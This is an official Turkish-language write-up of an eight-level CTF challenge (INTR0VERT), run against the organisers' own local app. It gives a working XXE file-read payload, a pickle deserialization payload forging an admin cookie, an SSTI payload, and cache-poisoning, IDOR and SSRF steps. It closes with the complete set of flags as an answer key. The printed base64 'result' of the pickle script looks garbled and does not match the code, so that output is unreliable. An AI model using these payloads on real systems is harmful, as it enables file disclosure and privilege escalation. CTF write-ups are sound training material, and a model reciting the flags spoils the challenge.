# Official Writeup


## Reverse Engineering

![alt text](statics/image-16.png)

decompile ettikten sonra üretilmiş bir şifreli veriyi çözmek üzerineydi. Python kullanarak otomatik çözümleme scripti geliştirdim:

```python
import base64

def xor_bytes(data: bytes, key: bytes) -> bytes:
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def shift_left_circular(data: bytes, s: int) -> bytes:
 
    l = len(data)
    tmp = bytearray(l)
    for i in range(l):
        tmp[i] = data[(i + l + s) % l]
    return bytes(tmp)

b64_input = "R1QiPismN288Kjk9FS8jMQ9NSl1cbURdX1BAUUZLZ0RfR1=="
data = base64.b64decode(b64_input)
print(data)


key2 = b"we_were_joking"  
key1 = b"obfuscation"     


step1 = xor_bytes(data, key2)
print(step1)


step2 = shift_left_circular(step1, 3)
print(step2)


step3 = xor_bytes(step2, key1)
print(step3)


```

Çıktılar:

```bash
b'GT">+&7o<*9=\x15/#1\x0fMJ]\\mD]_P@QFKgD_G'
b'01}INTR0VERT{HTTP://92.249.61.83:5'
b'INTR0VERT{HTTP://92.249.61.83:501}'
b"&,2'C5$&=\x14&;66O\\LXFG]ZVLPD][RN\\__\x12"
```

Reverse kısmından elde edilen flag ile web sitesine gidilmesi gerekiyor. Official writeup oldugundan localhostta çalıştırıyorum projeyi



# 1. Flag

**pek bir şey demeye gerek yok kaynak koddaki binary ile flag elde ediliyor**
![alt text](statics/image.png)

![alt text](statics/image-1.png)



# 2. Flag

![alt text](statics/image-2.png)

**veri iletiminin diğer yolu olarak XML aklımıza geliyor XXE açığı olduğunu görüyoruz ayrıca XML verisi dışında başka bir şey girince `xml parser error` veriyordu ordan da anlayabilirdik**


#### Palyload

```xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///flags/flag2.txt"> ]>
<userInput>&xxe;</userInput>

```

![alt text](statics/image-3.png)



# 3. Flag

**bu soruda amaç her şeyin göründüğü gibi olmadığı SQLi gibi görünen bir IDOR sorusu**


![alt text](statics/image-4.png)


# 4. Flag

**SSRF mi LFI mi karar veremedim kolay bir soruydu**

![alt text](statics/image-5.png)



# 5. Flag

**pek karşılaşılmayan bir cache poisoning sorusuydu Burp Suite kullanılması gerekiyordu**


!![alt text](statics/image-6.png)

X-Forwarded-Host eklendiğinde ilk istekte cache giriyor ikinci istekte cache’den flag geliyor webhook kullanıyorsanız oradan da flag alınabiliyor


![alt text](statics/image-7.png)





# 6. Flag

**Deserialization sorusu.**

![alt text](statics/image-8.png)

Verilen bilgilerden yola çıkarak pickle, base64 ve `is_admin` alanının serialize edilmek için kullanıldığını anlıyoruz. Cookie’de serialized_data'yı kullanacağız.

```python

import pickle
import base64

class Admin:
    def __init__(self):
        self.is_admin = True

payload = Admin()
encoded_payload = base64.b64encode(pickle.dumps(payload)).decode()
print(encoded_payload)

# result:
# gASVQgAAAAAAAACMCF9fbW9kdWxlX18YCGJ1aWx0aW5ncZOHkYlygXGUGAtjbGFzc2VzX18YBUFkbWluqSgJdQEoWAgAaXNfYWRtaW6UjAN0cnVlgXF1Lg==

```
cookie’ye serialized datayı eklediğimizde:

![alt text](statics/image-10.png)
flag’i alıyoruz.

---

# 7. Flag

**SSTI sorusuydu.** belliydi açıklamdan "Gönder" tıklandığında cookie içeriğini veriyor. Buradan cookie’de olduğunu düşünülmesi gerekiyordu.

![alt text](statics/image-11.png)

Random bir value ile `{{flags["level7"]}}` payload’ını yolladım ve flag’i aldım.

![alt text](statics/image-12.png)

---

# 8. Flag

**Tam bir SSRF sorusu; level4’e dönmem gerekti. Uygulama 501 portunda çalışıyor ama içerden 5000 portunda çalışıyor (Flask default port).**


![alt text](statics/image-13.png)
---


![alt text](statics/image-14.png)
![alt text](statics/image-15.png)

# Tüm Flagler

```python
flags = {
    "level1": "INTR0VERT{y0u_f0und_w3lc0me_t0_intr0_0137}",
    "level2": "INTR0VERT{xx3_w4s_e4sy_4nd_y0u_kn0w_it_035}",
    "level3": "INTR0VERT{1d0r_1s_funny_with_n3g4tiv3_numb3r5_999}",
    "level4": "INTR0VERT{SSRF_0r_LF1_m4ybe_y0u_cry_55555513}",
    "level5": "INTR0VERT{c4ch3_p01s0n1ng_1s_n0t_4_g00d_for_st0mach}",
    "level6": "INTR0VERT{D3S3RI4L1Z4TI0N_1S_D4NG3R0US_with_p1ckle}",
    "level7": "INTR0VERT{SSTI_is_b4d_1d3a_d4ngerous_1n_c00k1e}",
    "level8": "INTR0VERT{L0C4L_H0ST_1S_S3CR3T_4L3V3L_8_f1n4l_flag_3xtr0v3rt}",
}
```
